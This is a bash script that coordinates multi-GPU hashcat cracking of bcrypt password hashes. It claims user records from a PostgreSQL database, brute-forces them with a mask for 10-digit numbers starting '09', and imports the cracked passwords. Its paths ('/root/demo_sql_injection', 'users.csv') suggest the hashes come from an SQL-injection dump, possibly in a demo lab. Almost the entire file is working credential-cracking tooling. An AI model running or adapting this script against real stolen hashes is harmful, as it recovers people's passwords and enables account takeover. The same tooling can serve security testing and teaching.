#!/bin/bash
# Multi-GPU Hashcat Cracking with PostgreSQL Coordination
# Requirements: hashcat, NVIDIA GPU + CUDA drivers

DB_HOST="localhost"
DB_PORT="5432"
DB_NAME="brute_force_db"
DB_USER="bf_admin"
DB_PASS="CHANGE_ME_SECURE_PASSWORD"
WORKER_ID="hashcat_$(hostname)_$$"

# Target hashes file (from users.csv)
HASHES_FILE="/tmp/hashcat_hashes.txt"
OUTPUT_DIR="/root/demo_sql_injection/hashcat_output"
mkdir -p "$OUTPUT_DIR"

# Claim a user for work and export their hash
claim_result=$(psql -h "$DB_HOST" -p "$DB_PORT" -U "$DB_USER" -d "$DB_NAME" -t -c \
    "SELECT * FROM claim_user_for_work('$WORKER_ID', 'hashcat');")

if [ -z "$claim_result" ]; then
    echo "No users available to crack. All cracked or in progress."
    exit 0
fi

# Parse result: user_id|username|password_hashed
USER_ID=$(echo "$claim_result" | awk -F '|' '{print $1}' | xargs)
USERNAME=$(echo "$claim_result" | awk -F '|' '{print $2}' | xargs)
PASSWORD_HASHED=$(echo "$claim_result" | awk -F '|' '{print $3}' | xargs)

echo "[*] Claimed user: $USERNAME (ID: $USER_ID)"
echo "[*] Worker: $WORKER_ID"

# Create hash file in hashcat format
echo "$PASSWORD_HASHED" > "$HASHES_FILE"

# Check GPU availability
if command -v nvidia-smi &> /dev/null; then
    GPU_COUNT=$(nvidia-smi --list-gpus | wc -l)
    echo "[*] Detected $GPU_COUNT NVIDIA GPU(s)"
else
    echo "[!] No NVIDIA GPUs detected. Use John the Ripper instead."
    # Release user before exiting
    psql -h "$DB_HOST" -p "$DB_PORT" -U "$DB_USER" -d "$DB_NAME" -c \
        "SELECT release_user_work($USER_ID, '$WORKER_ID');" > /dev/null
    exit 1
fi

# Generate custom mask file: 09xxxxxxxx
MASK_FILE="/tmp/mask_${USER_ID}.hcmask"
cat > "$MASK_FILE" << 'EOF'
09?d?d?d?d?d?d?d?d
EOF

# Start heartbeat in background
keep_heartbeat() {
    while true; do
        psql -h "$DB_HOST" -p "$DB_PORT" -U "$DB_USER" -d "$DB_NAME" -c \
            "SELECT update_work_heartbeat($USER_ID, '$WORKER_ID');" > /dev/null 2>&1
        sleep 30
    done
}

keep_heartbeat &
HEARTBEAT_PID=$!

# Trap to ensure cleanup
trap "kill $HEARTBEAT_PID 2>/dev/null; psql -h '$DB_HOST' -p '$DB_PORT' -U '$DB_USER' -d '$DB_NAME' -c \"SELECT release_user_work($USER_ID, '$WORKER_ID');\"; exit" INT TERM EXIT

# Run hashcat with multiple GPUs
echo "[*] Starting hashcat attack on $USERNAME..."
hashcat \
    -m 3200 \
    -a 3 \
    --optimized-kernel-enable \
    --force \
    --quiet \
    --status \
    --status-timer=10 \
    --potfile-path="$OUTPUT_DIR/hashcat.pot" \
    --outfile="$OUTPUT_DIR/cracked_${USER_ID}.txt" \
    --outfile-format=2 \
    --backend-devices=$GPU_COUNT \
    --bitmap-max=9 \
    --kernel-loops=256 \
    --workload-profile=3 \
    "$HASHES_FILE" \
    "$MASK_FILE"

HASHCAT_EXIT=$?

# Stop heartbeat
kill $HEARTBEAT_PID 2>/dev/null

# Import results if crack was successful
if [ $HASHCAT_EXIT -eq 0 ] || [ $HASHCAT_EXIT -eq 1 ]; then
    if [ -f "$OUTPUT_DIR/cracked_${USER_ID}.txt" ]; then
        echo "[*] Importing results..."
        python3 /root/demo_sql_injection/import_hashcat_results.py "$OUTPUT_DIR/cracked_${USER_ID}.txt" "$WORKER_ID" "$USER_ID"
    fi
fi

# Release user work
echo "[*] Releasing user $USERNAME..."
psql -h "$DB_HOST" -p "$DB_PORT" -U "$DB_USER" -d "$DB_NAME" -c \
    "SELECT release_user_work($USER_ID, '$WORKER_ID');" > /dev/null

trap - INT TERM EXIT
echo "[*] Done."
